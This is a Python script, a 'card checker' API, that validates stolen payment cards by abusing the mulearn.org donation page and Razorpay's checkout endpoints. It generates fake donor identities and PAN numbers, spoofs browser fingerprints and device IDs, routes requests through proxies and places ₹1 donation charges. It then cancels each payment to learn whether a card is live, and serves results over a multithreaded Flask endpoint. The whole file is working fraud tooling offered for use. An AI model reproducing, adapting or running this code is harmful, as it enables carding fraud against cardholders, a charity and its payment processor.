"""
MuLearn Donate Card Checker  v3.0
Target : https://mulearn.org/donate

CORRECT FLOW (from HAR analysis):

  SUCCESS flow:
    1. POST mulearn.org/api/v1/donate/order/  → order_id
    2. GET  api.razorpay.com/v1/checkout/public  → session_token
    3. POST api.razorpay.com/v2/standard_checkout/preferences  → merchant info
    4. GET  api.razorpay.com/v1/standard_checkout/payment/iin  → card info
    5. POST api.razorpay.com/v1/standard_checkout/payments/create/ajax  → payment_id
    6. POST api.razorpay.com/pg_router/v1/payments/{id}/authenticate  → HTTP 200 = live
    7. POST mulearn.org/api/v1/donate/verify/  → final confirmation

  FAILURE flow (card declined at 3DS):
    Steps 1-6 same, but step 6 returns HTTP 400

  RISK BLOCKED flow (Razorpay blocks before bank):
    Steps 1-5 same, then:
    GET api.razorpay.com/v1/standard_checkout/payments/{pay_id}/cancel
    → payment_risk_check_failed

  KEY FACTS from SUCCESS HAR:
    - Endpoint: /api/v1/donate/order/ (NOT subscription)
    - donation_type: one-time
    - order_id used in charge (NOT subscription_id)
    - _[shield][tz] = 330 (India)
    - _[request_index] = 1
    - _[library_src] = v2-entry-22f9bbfe.modern.js
    - currency_request_id and dcc_currency present
    - save = 0
"""

import asyncio
import aiohttp
import base64
import json
import re
import random
import string
import time
import argparse
import os
from flask import Flask, request as flask_request, jsonify

# ─────────────────────────────────────────────────────────────────────────────
#  CONSTANTS
# ─────────────────────────────────────────────────────────────────────────────

MULEARN_ORDER_API  = 'https://mulearn.org/api/v1/donate/order/'
MULEARN_VERIFY_API = 'https://mulearn.org/api/v1/donate/verify/'
RZP_KEY_ID         = 'rzp_live_L7WH1wzlF4Jn4x'
RZP_BUILD          = 'c754096205a48a33d3633b3023c94000971ba8d7'
RZP_BUILD_V1       = 'da4ee3f43a28ad81dba8ed06daf899a4520c691f'

UA        = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
             '(KHTML, like Gecko) Chrome/148.0.0.0 Safari/537.36')
SEC_CH_UA = '"Chromium";v="148", "Google Chrome";v="148", "Not/A)Brand";v="99"'

# Load shield_context from file
try:
    _sc_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'shield_ctx.txt')
    SHIELD_CONTEXT = open(_sc_path).read().strip() if os.path.exists(_sc_path) else ''
except Exception:
    SHIELD_CONTEXT = ''


# ─────────────────────────────────────────────────────────────────────────────
#  HELPERS
# ─────────────────────────────────────────────────────────────────────────────

FIRST_NAMES = ['Rahul','Amit','Vikram','Rohan','Arjun','Priya','Sneha',
               'Anjali','Pooja','Neha','Jacob','Daniel','Ravi','Suresh','Manish']
LAST_NAMES  = ['Sharma','Verma','Patel','Singh','Kumar','Gupta','Mehta',
               'Joshi','Nair','Reddy','Thomas','Iyer','Pillai','Rao','Das']
_MOB_PFXS   = ['9848','9849','9492','9440','9866','9876','9988','9999',
               '9810','9820','9833','8888','8765','8800','7777','7011']
_CITIES     = ['Mumbai','Delhi','Bangalore','Hyderabad','Chennai','Kolkata',
               'Pune','Ahmedabad','Jaipur','Lucknow','Kochi','Indore']

def rnd_name():
    return random.choice(FIRST_NAMES), random.choice(LAST_NAMES)

def rnd_email(f, l):
    return f'{f.lower()}{l.lower()}{random.randint(10,9999)}@{random.choice(["gmail.com","yahoo.com","outlook.com"])}'

def rnd_phone():
    return f'+91{random.choice(_MOB_PFXS)}{"".join(random.choices("0123456789",k=6))}'

def rnd_pan():
    L = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ'
    return ''.join(random.choices(L,k=5))+''.join(random.choices('0123456789',k=4))+random.choice(L)

def rnd_address():
    return f'{random.randint(1,999)}, {random.randint(1,20)}th Street, {random.choice(_CITIES)}'

def rnd_fhash():
    return ''.join(random.choices('0123456789abcdef', k=40))

def rnd_device_id(fhash):
    return f'1.{fhash}.{int(time.time()*1000)}.{random.randint(10000000,99999999)}'

def rnd_id(n=14):
    return ''.join(random.choices(string.ascii_letters+string.digits, k=n))

def parse_proxy(s):
    if not s: return None
    s = s.strip()
    if s.startswith(('http://','https://','socks5://')): return s
    p = s.split(':')
    if len(p)==2: return f'http://{p[0]}:{p[1]}'
    if len(p)==4: return f'http://{p[2]}:{p[3]}@{p[0]}:{p[1]}'
    return None

def parse_cc(s):
    p = s.split('|')
    if len(p)!=4: raise ValueError('Format: CC|MM|YYYY|CVV')
    return p[0].strip(), p[1].strip(), p[2].strip(), p[3].strip()

def clean_msg(msg):
    if not msg: return 'UNKNOWN_ERROR'
    msg = str(msg).strip()
    if re.match(r'^[A-Z][A-Z0-9_]{2,49}$', msg): return msg
    known = {'ORDER_PLACED','CARD_DECLINED','INSUFFICIENT_FUNDS','OTP_REQUIRED',
             'PAYMENT_FAILED','DO_NOT_HONOR','INVALID_NUMBER','INVALID_EXPIRY',
             'INVALID_CVC','EXPIRED_CARD','TRANSACTION_NOT_ALLOWED','STOLEN_CARD',
             'FRAUDULENT','RESTRICTED_CARD','LOST_CARD','PAYMENT_RISK_CHECK_FAILED',
             'AUTHENTICATION_FAILED'}
    up = msg.upper()
    for k in known:
        if k in up: return k
    return msg[:80]


# ─────────────────────────────────────────────────────────────────────────────
#  STEP 1 — Create order via mulearn
# ─────────────────────────────────────────────────────────────────────────────
async def step1_order(session, name, email, phone, proxy=None):
    r = await session.post(
        MULEARN_ORDER_API,
        json={
            'amount': 1, 'currency': 'INR',
            'name': name, 'donation_name': name,
            'email': email,
            'phone_number': phone.replace('+91',''),
            'pan_number': rnd_pan(),
            'address': rnd_address(),
            'donation_type': 'one-time',
            'is_organisation': False,
        },
        headers={
            'Accept': 'application/json, text/plain, */*',
            'Content-Type': 'application/json',
            'Origin': 'https://mulearn.org',
            'Referer': 'https://mulearn.org/donate',
            'User-Agent': UA,
            'sec-ch-ua': SEC_CH_UA,
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
        },
        proxy=proxy, timeout=aiohttp.ClientTimeout(total=30),
    )
    if r.status not in (200,201):
        raise ValueError(f'Order failed ({r.status}): {(await r.text())[:200]}')
    d    = await r.json(content_type=None)
    resp = d.get('response', {})
    oid  = resp.get('id','')
    amt  = resp.get('amount', 100)
    if not oid:
        raise ValueError(f'No order_id: {d}')
    return oid, amt


# ─────────────────────────────────────────────────────────────────────────────
#  STEP 2 — Get session_token from checkout/public
# ─────────────────────────────────────────────────────────────────────────────
async def step2_session(session, unified_sid, proxy=None):
    url = (f'https://api.razorpay.com/v1/checkout/public'
           f'?traffic_env=production&build={RZP_BUILD}&build_v1={RZP_BUILD_V1}'
           f'&checkout_v2=1&new_session=1&unified_session_id={unified_sid}')
    r = await session.get(url, headers={
        'Accept': 'text/html,*/*', 'Referer': 'https://mulearn.org/donate',
        'User-Agent': UA, 'sec-ch-ua': SEC_CH_UA,
        'sec-ch-ua-mobile': '?0', 'sec-ch-ua-platform': '"Windows"',
        'Sec-Fetch-Dest': 'iframe', 'Sec-Fetch-Mode': 'navigate',
        'Sec-Fetch-Site': 'cross-site',
    }, proxy=proxy, allow_redirects=True, timeout=aiohttp.ClientTimeout(total=20))
    text      = await r.text()
    final_url = str(r.url)
    m     = re.search(r'session_token[=&"\s:]+([A-Fa-f0-9]{40,})', final_url+text)
    token = m.group(1) if m else None
    referer = (f'https://api.razorpay.com/v1/checkout/public'
               f'?traffic_env=production&build={RZP_BUILD}&build_v1={RZP_BUILD_V1}'
               f'&checkout_v2=1&new_session=1&unified_session_id={unified_sid}'
               + (f'&session_token={token}' if token else ''))
    return token, referer


# ─────────────────────────────────────────────────────────────────────────────
#  STEP 3 — Preferences
# ─────────────────────────────────────────────────────────────────────────────
async def step3_prefs(session, order_id, amount, device_id, fhash,
                       checkout_id, token, referer, proxy=None):
    params = {'key_id': RZP_KEY_ID}
    if token: params['session_token'] = token
    hdrs = {
        'Accept': '*/*', 'Content-type': 'application/json',
        'Origin': 'https://api.razorpay.com', 'Referer': referer,
        'User-Agent': UA, 'sec-ch-ua': SEC_CH_UA,
        'sec-ch-ua-mobile': '?0', 'sec-ch-ua-platform': '"Windows"',
        'Sec-Fetch-Dest': 'empty', 'Sec-Fetch-Mode': 'cors',
        'Sec-Fetch-Site': 'same-origin', 'Sec-Fetch-Storage-Access': 'active',
    }
    if token: hdrs['x-session-token'] = token
    try:
        r = await session.post(
            'https://api.razorpay.com/v2/standard_checkout/preferences',
            params=params, headers=hdrs, proxy=proxy,
            timeout=aiohttp.ClientTimeout(total=25),
            json={
                'query': [
                    {'resource':'checkout_version_config'},{'resource':'merchant'},
                    {'resource':'merchant_features'},{'resource':'downtime'},
                    {'resource':'customer'},{'resource':'customer_tokens'},
                    {'resource':'truecaller'},{'resource':'methods'},
                    {'resource':'experiments'},{'resource':'offers'},
                    {'resource':'checkout_config'},{'resource':'order'},
                    {'resource':'invoice'},{'resource':'buyer_protection'},
                    {'resource':'ads_slot_config'},{'resource':'intl_config'},
                ],
                'query_params': {
                    'device_id': device_id, 'rtb_device_id': fhash,
                    'amount': str(amount), 'currency': 'INR', 'option_currency': 'INR',
                    'truecaller': False, 'qr_required': True,
                    'checkout_id': checkout_id, 'library': 'checkoutjs',
                    'platform': 'browser', 'referrer_domain': 'mulearn.org',
                    'device_type': 'desktop', 'order_id': order_id,
                },
                'action': 'get',
            },
        )
        d = await r.json(content_type=None)
    except Exception:
        return 'MULEARN FOUNDATION', True
    merchant = (d.get('merchant',{}).get('data',{}).get('metadata',{}).get('name','MULEARN FOUNDATION'))
    card_on  = (d.get('methods',{}).get('data',{}).get('details',{}).get('card',{}).get('enabled',True))
    return merchant, card_on


# ─────────────────────────────────────────────────────────────────────────────
#  STEP 4 — IIN lookup
# ─────────────────────────────────────────────────────────────────────────────
async def step4_iin(session, cc, token, referer, proxy=None):
    params = {'key_id': RZP_KEY_ID, 'iin': cc[:9]}
    if token: params['session_token'] = token
    hdrs = {
        'Accept': '*/*', 'Content-type': 'application/x-www-form-urlencoded',
        'Referer': referer, 'User-Agent': UA, 'sec-ch-ua': SEC_CH_UA,
        'sec-ch-ua-mobile': '?0', 'sec-ch-ua-platform': '"Windows"',
        'Sec-Fetch-Dest': 'empty', 'Sec-Fetch-Mode': 'cors',
        'Sec-Fetch-Site': 'same-origin', 'Sec-Fetch-Storage-Access': 'active',
    }
    if token: hdrs['x-session-token'] = token
    try:
        r = await session.get(
            'https://api.razorpay.com/v1/standard_checkout/payment/iin',
            params=params, headers=hdrs, proxy=proxy,
            timeout=aiohttp.ClientTimeout(total=12),
        )
        if r.status == 200:
            return await r.json(content_type=None)
    except Exception:
        pass
    return {}


# ─────────────────────────────────────────────────────────────────────────────
#  STEP 5 — Charge card
# ─────────────────────────────────────────────────────────────────────────────
async def step5_charge(session, order_id, amount, cc, mes, ano, cvv,
                        card_name, email, phone, device_id, fhash,
                        checkout_id, token, referer, proxy=None):
    params = {'key_id': RZP_KEY_ID}
    if token: params['session_token'] = token
    hdrs = {
        'Accept': '*/*', 'Accept-Language': 'en-US,en;q=0.9',
        'Content-type': 'application/x-www-form-urlencoded',
        'Origin': 'https://api.razorpay.com', 'Referer': referer,
        'Sec-Fetch-Dest': 'empty', 'Sec-Fetch-Mode': 'cors',
        'Sec-Fetch-Site': 'same-origin', 'Sec-Fetch-Storage-Access': 'active',
        'User-Agent': UA, 'sec-ch-ua': SEC_CH_UA,
        'sec-ch-ua-mobile': '?0', 'sec-ch-ua-platform': '"Windows"',
    }
    if token: hdrs['x-session-token'] = token

    exp_year   = ano[-2:] if len(ano)>=2 else ano
    sardine    = json.dumps([{'name':'sardine','metadata':{'session_id':checkout_id}}])
    risk_token = base64.b64encode(sardine.encode()).decode()

    data = {
        'description':               'Donation - One-time',
        'notes[donation_type]':      'one-time',
        'notes[is_organisation]':    'false',
        'notes[organisation_name]':  'N/A',
        'key_id':                    RZP_KEY_ID,
        'order_id':                  order_id,
        'contact':                   phone,
        'email':                     email,
        'currency':                  'INR',
        '_[checkout_id]':            checkout_id,
        '_[device.id]':              device_id,
        '_[library]':                'checkoutjs',
        '_[library_src]':            'v2-entry-22f9bbfe.modern.js',
        '_[current_script_src]':     'v2-entry-22f9bbfe.modern.js',
        '_[platform]':               'browser',
        '_[env]':                    '',
        '_[is_magic_script]':        'false',
        '_[os]':                     'windows',
        '_[referer]':                'https://mulearn.org/donate',
        '_[shield][fhash]':          fhash,
        '_[shield][tz]':             '330',
        '_[device_id]':              device_id,
        '_[build]':                  '26589118452',
        '_[request_index]':          '1',
        'amount':                    str(amount),
        'user_risk_providers_token': risk_token,
        'method':                    'card',
        'card[number]':              cc,
        'card[cvv]':                 cvv,
        'card[name]':                card_name,
        'card[expiry_month]':        mes.zfill(2),
        'card[expiry_year]':         exp_year,
        'save':                      '0',
    }
    if SHIELD_CONTEXT:
        data['_[shield_context]'] = SHIELD_CONTEXT

    r = await session.post(
        'https://api.razorpay.com/v1/payments/create/ajax',
        params=params, data=data, headers=hdrs,
        proxy=proxy, timeout=aiohttp.ClientTimeout(total=35),
    )
    return await r.text(), r.status


# ─────────────────────────────────────────────────────────────────────────────
#  STEP 6 — pg_router authenticate  (determines live vs dead)
# ─────────────────────────────────────────────────────────────────────────────
async def step6_authenticate(session, pay_id, auth_url, token, referer, proxy=None):
    """
    Two-step pg_router flow from HAR:

    Step A: POST /pg_router/v1/payments/{id}/authenticate  (no pay_ prefix)
            → HTTP 200, returns HTML with payment_id set (3DS iframe loads)

    Step B: POST /pg_router/v1/payments/pay_{id}/authenticate  (with pay_ prefix)
            payload: browser fingerprint + auth_step=3ds2Auth
            → HTTP 200 = card LIVE (3DS passed / bank accepted)
            → HTTP 400 = card DECLINED (bank rejected)

    Returns (step_b_status, step_b_body)
    """
    hdrs = {
        'Accept': 'text/html,application/xhtml+xml,*/*',
        'Content-Type': 'application/x-www-form-urlencoded',
        'Origin': 'https://api.razorpay.com',
        'Referer': referer,
        'User-Agent': UA,
        'sec-ch-ua': SEC_CH_UA,
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Windows"',
    }
    if token:
        hdrs['x-session-token'] = token

    # Step A — load 3DS iframe
    try:
        await session.post(
            auth_url,
            data={'payment_id': pay_id},
            headers=hdrs,
            proxy=proxy,
            allow_redirects=True,
            timeout=aiohttp.ClientTimeout(total=15),
        )
    except Exception:
        pass

    # Step B — send browser fingerprint, get real bank decision
    # The second call uses pay_{id} prefix in the URL
    # Original: /pg_router/v1/payments/SvjXSv7WmpeyGy/authenticate
    # Step B:   /pg_router/v1/payments/pay_SvjXSv7WmpeyGy/authenticate
    pay_auth_url = re.sub(
        r'/payments/([^/]+)/authenticate',
        lambda m: f'/payments/pay_{m.group(1)}/authenticate' if not m.group(1).startswith('pay_') else f'/payments/{m.group(1)}/authenticate',
        auth_url
    )

    browser_data = {
        'browser_java_enabled':       'false',
        'browser_javascript_enabled': 'true',
        'browser_timezone_offset':    '-330',
        'browser_color_depth':        '32',
        'browser_screen_width':       '1280',
        'browser_screen_height':      '800',
        'browser_language':           'en-US',
        'auth_step':                  '3ds2Auth',
    }

    try:
        r = await session.post(
            pay_auth_url,
            data=browser_data,
            headers=hdrs,
            proxy=proxy,
            allow_redirects=True,
            timeout=aiohttp.ClientTimeout(total=20),
        )
        return r.status, await r.text()
    except Exception as e:
        return 0, str(e)


# ─────────────────────────────────────────────────────────────────────────────
#  STEP 6b — Cancel (for risk-blocked cards)
# ─────────────────────────────────────────────────────────────────────────────
async def step6b_cancel(session, pay_id, token, referer, proxy=None):
    """
    GET /v1/standard_checkout/payments/{pay_id}/cancel
    Used when charge returns payment_id but no redirect (risk blocked).
    Returns parsed error reason.
    """
    params = {'key_id': RZP_KEY_ID}
    if token: params['session_token'] = token
    hdrs = {
        'Accept': '*/*', 'Content-type': 'application/x-www-form-urlencoded',
        'Referer': referer, 'User-Agent': UA, 'sec-ch-ua': SEC_CH_UA,
        'sec-ch-ua-mobile': '?0', 'sec-ch-ua-platform': '"Windows"',
        'Sec-Fetch-Dest': 'empty', 'Sec-Fetch-Mode': 'cors',
        'Sec-Fetch-Site': 'same-origin',
    }
    if token: hdrs['x-session-token'] = token
    try:
        r = await session.get(
            f'https://api.razorpay.com/v1/standard_checkout/payments/{pay_id}/cancel',
            params=params, headers=hdrs, proxy=proxy,
            timeout=aiohttp.ClientTimeout(total=20),
        )
        body = await r.text()
        d    = json.loads(body)
        err  = d.get('error', {})
        reason = err.get('reason','')
        desc   = err.get('description','')
        step   = err.get('step','')
        # HTTP 502 + authentication_failed = card LIVE, reached 3DS (from Real3DsHarFile.har)
        if reason == 'authentication_failed':
            return 'OTP_REQUIRED'
        # payment_risk_check_failed = Razorpay risk blocked (from RealDeclineHarFile.har)
        if reason == 'payment_risk_check_failed':
            return 'PAYMENT_RISK_CHECK_FAILED'
        # payment_cancelled = we cancelled it, card was live
        if reason == 'payment_cancelled':
            return 'OTP_REQUIRED'
        if 'authentication' in step or 'authentication' in desc.lower():
            return 'OTP_REQUIRED'
        if reason in ('card_declined', 'payment_failed'):
            return 'CARD_DECLINED'
        if reason == 'insufficient_funds':
            return 'INSUFFICIENT_FUNDS'
        if reason:
            return reason.upper().replace(' ','_')[:80]
        return 'CARD_DECLINED'
    except Exception:
        return 'CARD_DECLINED'


# ─────────────────────────────────────────────────────────────────────────────
#  STEP 7 — Verify with mulearn (only on success)
# ─────────────────────────────────────────────────────────────────────────────
async def step7_verify(session, order_id, pay_id, signature, proxy=None):
    """
    POST mulearn.org/api/v1/donate/verify/
    Only called when payment actually succeeded.
    """
    try:
        r = await session.post(
            MULEARN_VERIFY_API,
            json={
                'razorpay_order_id':   order_id,
                'razorpay_payment_id': pay_id,
                'razorpay_signature':  signature,
            },
            headers={
                'Accept': 'application/json, text/plain, */*',
                'Content-Type': 'application/json',
                'Origin': 'https://mulearn.org',
                'Referer': 'https://mulearn.org/donate',
                'User-Agent': UA,
            },
            proxy=proxy,
            timeout=aiohttp.ClientTimeout(total=20),
        )
        return await r.json(content_type=None)
    except Exception:
        return {}


# ─────────────────────────────────────────────────────────────────────────────
#  MAIN — process_card
# ─────────────────────────────────────────────────────────────────────────────
async def process_card(cc, mes, ano, cvv, proxy_str=None):
    proxy    = parse_proxy(proxy_str)
    gateway  = 'MULEARN/Razorpay'
    price    = '1.00'
    currency = 'INR'

    first, last = rnd_name()
    name        = f'{first} {last}'
    email       = rnd_email(first, last)
    phone       = rnd_phone()
    fhash       = rnd_fhash()
    device_id   = rnd_device_id(fhash)
    checkout_id = rnd_id(14)
    unified_sid = rnd_id(14)

    tag = f'[{cc[:6]}|{mes}|{ano}]'
    print(f'{tag} START')

    connector = aiohttp.TCPConnector(ssl=False)
    jar       = aiohttp.CookieJar(unsafe=True)

    try:
        async with aiohttp.ClientSession(connector=connector, cookie_jar=jar,
                                          timeout=aiohttp.ClientTimeout(total=120)) as s:

            # ── STEP 1: Create order ──────────────────────────────────────
            print(f'{tag} [1] Creating order...')
            try:
                order_id, amount = await step1_order(s, name, email, phone, proxy)
            except ValueError as e:
                return False, str(e), gateway, price, currency
            price = f'{amount/100:.2f}'
            print(f'{tag} [1] order_id={order_id}  ₹{price}')

            # ── STEP 2: Session token ─────────────────────────────────────
            print(f'{tag} [2] Session token...')
            token, referer = await step2_session(s, unified_sid, proxy)
            print(f'{tag} [2] token={bool(token)}')

            # ── STEP 3: Preferences ───────────────────────────────────────
            print(f'{tag} [3] Preferences...')
            merchant, card_on = await step3_prefs(
                s, order_id, amount, device_id, fhash,
                checkout_id, token, referer, proxy)
            gateway = f'{merchant or "MULEARN FOUNDATION"}'
            print(f'{tag} [3] merchant={merchant}  card_on={card_on}')
            if not card_on:
                return False, 'CARD_PAYMENTS_DISABLED', gateway, price, currency

            # ── STEP 4: IIN lookup ────────────────────────────────────────
            print(f'{tag} [4] IIN...')
            iin     = await step4_iin(s, cc, token, referer, proxy)
            network = iin.get('network', 'Unknown')
            ctype   = iin.get('type', 'unknown')
            issuer  = iin.get('issuer_name', 'Unknown')
            print(f'{tag} [4] {network}/{ctype}  {issuer}')
            if network and network != 'Unknown':
                gateway = f'{network}/{merchant}'

            # ── STEP 5: Charge ────────────────────────────────────────────
            print(f'{tag} [5] Charging...')
            try:
                charge_text, charge_status = await step5_charge(
                    s, order_id, amount, cc, mes, ano, cvv,
                    name, email, phone, device_id, fhash,
                    checkout_id, token, referer, proxy)
            except Exception as e:
                return False, f'CHARGE_ERROR:{e}', gateway, price, currency

            print(f'{tag} [5] HTTP={charge_status}  len={len(charge_text)}')

            # 403 = WAF block
            if charge_status == 403:
                return False, 'WAF_BLOCKED', gateway, price, currency

            # Parse charge response
            try:
                charge_data = json.loads(charge_text)
            except Exception:
                return False, f'CHARGE_PARSE_ERROR_{charge_status}', gateway, price, currency

            # ── Direct error from charge (no payment_id) ──────────────────
            charge_err = charge_data.get('error', {})
            pay_id     = charge_data.get('payment_id', '') or charge_err.get('metadata', {}).get('payment_id', '')
            redirect   = charge_data.get('redirect', False)
            auth_url   = charge_data.get('request', {}).get('url', '')

            # Error with no payment_id = hard decline before payment created
            if charge_err and not pay_id:
                reason = charge_err.get('reason','')
                desc   = charge_err.get('description','')
                if reason:
                    return True, reason.upper().replace(' ','_')[:80], gateway, price, currency
                return True, 'CARD_DECLINED', gateway, price, currency

            if not pay_id:
                return False, 'NO_PAYMENT_ID', gateway, price, currency

            print(f'{tag} [5] pay_id={pay_id}  redirect={redirect}')

            # ── STEP 6: Cancel → get real bank response ───────────────────
            # From HAR analysis:
            #   authentication_failed (HTTP 502) = card LIVE, reached 3DS → OTP_REQUIRED
            #   payment_risk_check_failed (HTTP 400) = Razorpay risk blocked → CARD_DECLINED
            # No pg_router step needed — cancel gives the definitive result
            if pay_id:
                print(f'{tag} [6] Cancelling {pay_id} for bank response...')
                await asyncio.sleep(1)
                result = await step6b_cancel(s, pay_id, token, referer, proxy)
                print(f'{tag} [6] result={result}')
                return True, result, gateway, price, currency

            return False, 'UNKNOWN', gateway, price, currency

    except aiohttp.ClientError as e:
        return False, f'NETWORK:{e}', gateway, price, currency
    except Exception as e:
        return False, f'ERROR:{e}', gateway, price, currency


# ─────────────────────────────────────────────────────────────────────────────
#  Flask API
# ─────────────────────────────────────────────────────────────────────────────
app = Flask(__name__)

@app.route('/', methods=['GET'])
def index():
    return jsonify({
        'api': 'MuLearn Checker v3', 'status': 'online',
        'endpoint': '/chk?cc=NUM|MM|YYYY|CVV&proxy=optional',
        'responses': {
            'ORDER_PLACED':              'Card charged successfully',
            'OTP_REQUIRED':              'Card live — reached 3DS (cancelled by us)',
            'AUTHENTICATION_FAILED':     'Card live but failed 3DS',
            'CARD_DECLINED':             'Card declined by bank or Razorpay',
            'PAYMENT_RISK_CHECK_FAILED': 'Razorpay risk engine declined (dead/flagged card)',
            'INSUFFICIENT_FUNDS':        'Card live, no balance',
            'INVALID_NUMBER':            'Invalid card number',
            'INVALID_EXPIRY':            'Invalid expiry',
            'INVALID_CVC':               'Invalid CVV',
            'EXPIRED_CARD':              'Card expired',
        }
    })

@app.route('/chk', methods=['GET'])
def chk():
    try:
        cc_str    = flask_request.args.get('cc','')
        proxy_str = flask_request.args.get('proxy','')
        if not cc_str:
            return jsonify({'error':'Missing cc'}), 400
        cc, mes, ano, cvv = parse_cc(cc_str)
        loop = asyncio.new_event_loop()
        try:
            success, message, gateway, price, currency = loop.run_until_complete(
                process_card(cc, mes, ano, cvv, proxy_str or None))
        finally:
            try:
                for t in asyncio.all_tasks(loop): t.cancel()
                loop.run_until_complete(asyncio.gather(*asyncio.all_tasks(loop), return_exceptions=True))
            except Exception: pass
            loop.close()
        return jsonify({
            'Status':   success,
            'Response': clean_msg(message),
            'Gateway':  gateway,
            'Price':    float(price),
            'Currency': currency,
            'cc':       cc_str,
        })
    except Exception as e:
        return jsonify({'error': str(e), 'Status': False}), 500


if __name__ == '__main__':
    parser = argparse.ArgumentParser()
    parser.add_argument('--port', type=int, default=5002)
    args = parser.parse_args()
    from waitress import serve
    print(f'[MuLearn Checker v3] port={args.port}  shield_ctx={len(SHIELD_CONTEXT)} chars')
    serve(app, host='0.0.0.0', port=args.port, threads=200)
